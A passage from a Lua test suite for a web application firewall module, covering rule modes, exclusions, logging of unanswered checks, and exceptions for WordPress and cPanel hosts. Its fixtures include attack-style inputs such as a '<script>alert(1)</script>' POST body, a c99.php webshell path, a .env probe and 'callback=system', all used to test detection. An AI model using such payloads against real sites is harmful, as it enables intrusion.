  check(n("request") == 0, "an answer; and more header lines than an older engine reads, which the sender chose")
  ask({ uri = "/a" }, { ret = -1 })
  check(n("request") == 1, "a call that knows no answer")
  ask({ uri = "/a" }, { nr = { 502 } })
  ask({ uri = "/a" }, { hits = { { 614, "BUDGET", "502", 1 } }, nr = { 502 } })
  ask({ uri = "/a" }, { hits = { { 614, "BUDGET", "502", 2 } }, nr = { 502, 301 } })
  check(n("rules") == 1, "a rule it gave up; 614 speaks of the others")
  for _ = 1, 3 do ask({ uri = "/a" }, { raise = "boom\nx" }) end
  check(n("request") == 4 and n("gave_up") == 0, "errors")
  ask({ uri = "/a" }, {})
  check(n("request") == 4 and n("gave_up") == 1, "and then this worker asks no more")
  local l = lines("kind=waf_no_answer", from)
  check(#l == 3 and l[1]:find("what=request why=rc=-1 host=", 1, true), "a line each: " .. table.concat(l, " / "))
  now = now + 3600 -- the lines' minute is over; this dictionary forgets nothing
  d.set(d, "wafsilent_log|request", nil)
  fresh()
  ask({ uri = "/b", host = "b.gr" }, { raise = "boom\nx" })
  l = lines("what=request", from)
  check(#l == 2 and l[2]:find("boom\\x0Ax host=b.gr uri=/b", 1, true), "the error in one line: " .. tostring(l[2]))
  -- a login that could not be counted (no store, no room, an engine without the call): it passes
  for _, no in ipairs({ -1, -2, -3, 0, "none" }) do
    for id, t in pairs({ [501] = { "AUTH_WP_LOGIN", 0 }, [502] = { "AUTH_WP_LOGIN_HEAD", 0 }, [512] = { "AUTH_WP_XMLRPC_POST_BURST", 0 } }) do
      set_only({ id })
      now = now + 3600
      d.set(d, "wafsilent_log|request", nil)
      fresh()
      if no == "none" then req._set(engine, all_loaded, function() return "the request" end, nil) else rate_says = no end
      local at = #logged
      for _ = 1, 20 do check(not ask({ uri = "/a", host = "a.gr" }, { hits = { { id, t[1], "", t[2] } } }), id .. " not counted") end
      check(n("request") == 20 and #lines("why=count=" .. id .. ",rc=" .. (no == "none" and 0 or no) .. " host=a.gr", at) == 1,
        id .. " not counted (" .. no .. "): " .. n("request") .. " " .. tostring(logged[#logged]))
    end
  end
  -- a worker whose start failed never asks: that is no silence of the engine's rules' either
  now = now + 7200
  local broke = true
  fresh(function(...) if broke then broke = false; error("no rules") end return all_loaded(...) end)
  ask({ uri = "/a" }, {})
  ask({ uri = "/a" }, {})
  check(calls == 0 and n("gave_up") == 2, "a start that failed: " .. calls .. ", " .. n("gave_up"))
  fresh()
  ask({ uri = "/a" }, {})
  check(calls == 1 and n("gave_up") == 0, "a new worker asks")
  -- an engine with rules, and no way to name the request to it: said too
  now = now + 7200
  local real, C = ffi, { cfm_waf_request_v1 = function() end, cfm_waf_loaded_v1 = function() return 1 end }
  package.loaded["ffi"] = { cdef = function() end, C = setmetatable(C, { __index = function(_, k) error("no symbol " .. k) end }) }
  req._set(nil)
  ask({ uri = "/a" }, {})
  check(n("gave_up") == 1, "no resty.core.base: " .. n("gave_up"))
  C.cfm_waf_loaded_v1 = function() return 0 end
  req._set(nil)
  ask({ uri = "/a" }, {})
  check(n("gave_up") == 1, "nor has the engine rules: nothing to say")
  package.loaded["ffi"] = real
  now = now + 7200
  -- no engine at all is edge_health's to say
  req._set(nil)
  ask({ uri = "/a" }, {})
  check(n("request") == 0 and n("gave_up") == 0, "no engine")

  -- What stands behind each rule: 614 where the request brought it about, a count and a line
  -- where it is ours
  for _, id in ipairs(IDS) do
    set_only({ id })
    waf.set_rule(NAME[id], "block")
    waf.set_rule("rule_unanswered", "challenge_v2")
    fresh()
    now = now + 7200
    local s = "rule " .. id .. ": "
    local much = { hits = { { 614, "BUDGET", tostring(id), 1 } }, nr = { id } }
    local _, r, _, action = ask({ uri = "/x" }, much)
    check(r == "WAF_UNREAD:BUDGET" and action == "challenge_v2" and n("rules") == 0, s .. "too much to read: " .. tostring(r))
    check(not ask({ uri = "/x", skip_rule_ids = { [id] = true } }, much), s .. "too much to read, and excluded")
    local at = #logged
    d.set(d, "wafsilent_log|rules", nil)
    check(not ask({ uri = "/x" }, { nr = { id } }) and n("rules") == 1
      and #lines("kind=waf_no_answer what=rules why=nr=" .. id .. " ", at) == 1, s .. "given up: " .. n("rules"))
  end
  waf._native_set_loaded(nil)
  ngx.shared = was

  -- 614 itself
  fresh()
  set_only({ 502 })
  waf.set_rule(NAME[502], "block")
  waf.set_rule("rule_unanswered", "challenge_v2")
  local function unread(answer, more)
    local c = { uri = "/x", headers = {} }
    for k, v in pairs(more or {}) do c[k] = v end
    local _, reason, _, action, _, id = ask(c, answer)
    return reason and id .. " " .. reason .. " " .. action or ""
  end
  local SPENT = { hits = { { 614, "BUDGET", "301,502", 2 } }, nr = { 502, 301 } }
  check(unread(SPENT) == "614 WAF_UNREAD:BUDGET challenge_v2", "614: " .. unread(SPENT))
  check(unread({ hits = { { 614, "FAULT", "502", 1 } }, nr = { 502 } }) == "614 WAF_UNREAD:FAULT challenge_v2", "614: a fault")
  check(unread({ nr = { 502, 301 } }) == "", "no word of the engine's: no hit")
  check(unread(SPENT, { skip_rule_ids = { [502] = true } }) == "", "the one that acts is excluded")
  check(unread({ hits = { { 614, "BUDGET", "301", 2 } }, nr = { 502, 301 } }) == "614 WAF_UNREAD:BUDGET challenge_v2", "more than are named")
  check(unread({ hits = { { 614, "BUDGET", "301", 1 } }, nr = { 502, 301 } }) == "", "502 is not of them")
  waf.set_rule(NAME[502], "logonly")
  check(unread(SPENT) == "", "the rules log only on this node")

  waf.set_rule("rule_unanswered", "disabled")
end

-- ── The gates and the order that are check()'s ───────────────────────────────
do
  local function start() fresh() end
  start()
  -- 410 not reported, or not loaded, beside 413's hit: that one stands
  set_only({ 410, 413 })
  waf.set_rule(NAME[413], "block")
  local _, r = ask({ uri = "/x" }, { hits = { { 413, "PATH", "c99.php" } }, nr = { 410 } })
  check(r == "WAF_WEBSHELL:PATH:c99.php", "413 beside a 410 not reported: " .. tostring(r))

  -- a block ends the check where it stands: 602's is early, the held ones' late
  set_only({ 602, 413, 104 })
  for _, id in ipairs({ 602, 413, 104 }) do waf.set_rule(NAME[id], "block") end
  local all = { hits = { { 104, "ENV", ".env" }, { 413, "PATH", "c99.php" }, { 602, "IP_HOST", "192.0.2.7" } } }
  local function hits_of(more)
    for id, m in pairs(more or {}) do waf.set_rule(NAME[id], m) end
    local _, _, _, _, hits, rid = ask({ uri = "/x" }, all)
    local out = {}
    for _, h in ipairs(hits) do out[#out + 1] = h.waf_rule_id end
    return rid .. ": " .. table.concat(out, ",")
  end
  check(hits_of() == "602: 602", "602's block ends the check: " .. hits_of())
  -- 104 is held: an armed block on the same request keeps the headline, and the ban
  check(hits_of({ [602] = "logonly" }) == "413: 602,413", "413 in front of 104: " .. hits_of())
  check(hits_of({ [413] = "logonly" }) == "104: 602,413,104", "104 alone: " .. hits_of())

  -- 10042 and 10011, a batch that is not all here: number 1, a mark that counts only where
  -- 10042 is not asked
  do
    local NAMES = { OVERSIZE_WP_LOGGED_IN = "OVERSIZE:WP_LOGGED_IN", OVERSIZE = "OVERSIZE" }
    for tag, want in pairs(NAMES) do check(req.RULES[10042](tag, "", {}, 0, {}) == want, "10042: " .. tag) end
    local function said(more, n)
      local _, reason, _, action, _, id = ask({ uri = "/", skip_rule_ids = more }, { hits = { { 10011, "DESYNC", "", n }, { 10042, "OVERSIZE", "" } } })
      return tostring(id) .. " " .. tostring(action)
    end
    set_only({ 10011, 10042 })
    waf.set_rule(NAME[10011], "block")
    for mode, want in pairs({ block = "10042 block", challenge_click = "10042 challenge_click", logonly = "10042 logonly", disabled = "10011 block" }) do
      waf.set_rule(NAME[10042], mode)
      check(said(nil, 1) == want, "a mark that is 10042's, which is at " .. mode .. ": " .. said(nil, 1))
      check(said(nil, 0) == "10011 block", "a mark of its own, 10042 at " .. mode .. ": " .. said(nil, 0))
    end
  end

  -- the evidence line of 10034 and 10036 holds what the engine matched
  for id, t in pairs({ [10034] = { "NON_ORIGIN", 'http://a/"b', 'value="http://a/?b"' }, [10036] = { "PAGINATION", "system", 'value="callback=system"' } }) do
    set_only({ id })
    waf._evidence_reset()
    local n = #logged
    ask({ uri = "/x", host = "a.gr" }, { hits = { { id, t[1], t[2] } } })
    local l = lines("evidence rule=" .. id .. " ", n)
    check(#l == 1 and l[1]:find(t[3], 1, true), id .. "'s evidence line: " .. tostring(l[1]))
    waf._evidence_reset()
    n = #logged
    ask({ uri = "/x", skip_rule_ids = { [id] = true } }, { hits = { { id, t[1], t[2] } } })
    check(#lines("evidence rule=", n) == 0, id .. " excluded: no evidence line")
  end
  set_only({ 10034 })
  waf._evidence_reset()
  local n = #logged
  check(ask({ uri = "/x", host = "a.gr" }, { hits = { { 10034, "OVERSIZE", "x" } } }) and #lines("evidence rule=", n) == 0,
    "10034's OVERSIZE has nothing to show")

  -- 612's tag of a person in an app is only logged, whatever the rule does
  set_only({ 612 })
  waf.set_rule(NAME[612], "block")
  for tag, want in pairs({ NO_FETCH_META_IN_APP = "logonly", NO_FETCH_META_GFE = "block" }) do
    local _, _, _, a = ask({ uri = "/" }, { hits = { { 612, tag, "" } } })
    check(a == want, "612 " .. tag .. ": " .. tostring(a))
  end

  -- 330: who posts markup is known here only: a login, a CMS's admin pages, a client with
  -- credentials of its own, the site's own page
  set_only({ 330 })
  local mark = { hits = { { 330, "SCRIPT_TAG", "" } } }
  local function posted(more)
    local c = { uri = "/x", method = "POST", host = "a.gr", headers = {}, body = "a=<script>alert(1)</script>" }
    for k, v in pairs(more or {}) do c[k] = v end
    return (ask(c, mark))
  end
  check(posted(), "330 from anybody")
  for k, v in pairs({ cookie = "wordpress_logged_in_x=1", uri = "/administrator/index.php", headers = { authorization = "Basic x" } }) do
    check(not posted({ [k] = v }), "330 by its " .. k)
  end

  -- 701: an ftp:// address among a WordPress plugin's own settings
  set_only({ 701 })
  local function address(uri, tag) return (ask({ uri = uri }, { hits = { { 701, tag, "" } } })) end
  check(address("/a", "SSRF_FTP") and not address("/wp-admin/a.php", "SSRF_FTP") and not address("/wp-admin/", "SSRF_FTP"),
    "701, an ftp:// address")
  check(address("/wp-admin/a.php", "SSRF_GOPHER") and address("/a/wp-admin/a.php", "SSRF_FTP"), "701, another one, another place")

  -- 333: never stronger than 329, silenced with it, and not a shop's product export
  set_only({ 329, 333 })
  local cookie = { hits = { { 333, "BASE64", "" } } }
  for _, t in ipairs({ { "block", "block", "block" }, { "logonly", "block", "logonly" }, { "block", "logonly", "logonly" },
                       { "disabled", "block" }, { "block", "disabled" } }) do
    waf.set_rule(NAME[329], t[1])
    waf.set_rule(NAME[333], t[2])
    local _, _, _, action, _, id = ask({ uri = "/x" }, cookie)
    check(action == t[3] and (action == nil or id == 333), "329 at " .. t[1] .. ", 333 at " .. t[2] .. ": " .. tostring(action))
  end
  waf.set_rule(NAME[333], "block")
  check(not ask({ uri = "/x", skip_rule_ids = { [329] = true } }, cookie), "329 excluded: 333 with it")
  local real = det.is_wp_all_import_upload
  det.is_wp_all_import_upload = function(uri) return uri == "/wp-admin/admin.php" end
  check(not ask({ uri = "/wp-admin/admin.php" }, cookie) and ask({ uri = "/x" }, cookie), "333, WP All Import's upload")
  det.is_wp_all_import_upload = real

  -- 104: cPanel's web disk is known by its host, here only; and only as cPanel routes it
  set_only({ 104 })
  local reach, known = true, true
  local env = { hits = { { 104, "ENV", ".env" } } }
  local function disk(host) return (ask({ uri = "/public_html/.env", host = host }, env)) end
  package.loaded["cfm_panel_hosts"] = { is_proxy_panel_host = function(h) return known and h == "cpanel.a.gr" end,
                                        proxy_hosts_reach_panel = function() return reach end }
  check(not disk("webdisk.a.gr") and not disk("WebDisk.A.gr"), "a file on the owner's web disk")
  check(disk("webdisk.other.gr") and disk("a.gr"), "a host that is none")
  reach = false
  check(disk("webdisk.a.gr"), "a web disk that cPanel does not route: a made-up Host")
  package.loaded["cfm_panel_hosts"] = nil
  package.preload["cfm_panel_hosts"] = function() error("absent") end
  check(disk("webdisk.a.gr"), "nobody to ask")
  -- 447: the same
  package.preload["cfm_panel_hosts"] = nil
  package.loaded["cfm_panel_hosts"] = { is_proxy_panel_host = function(h) return h == "cpanel.a.gr" end,
                                        proxy_hosts_reach_panel = function() return true end }
  set_only({ 447 })
  env = { hits = { { 447, "UPLOADS", "" } } }
  check(not disk("webdisk.a.gr") and disk("a.gr"), "a PHP file saved on the owner's web disk")
  check(ask({ uri = "/wp-content/uploads/x.php/remote.php/", host = "a.gr" }, env), "447: /remote.php/ behind a shell")
  package.loaded["cfm_panel_hosts"] = nil
  package.preload["cfm_panel_hosts"] = nil
end

if fails > 0 then
  io.stderr:write(fails .. " failure(s)\n")
  os.exit(1)
end
print("cfm_waf_native_request_test: ok")
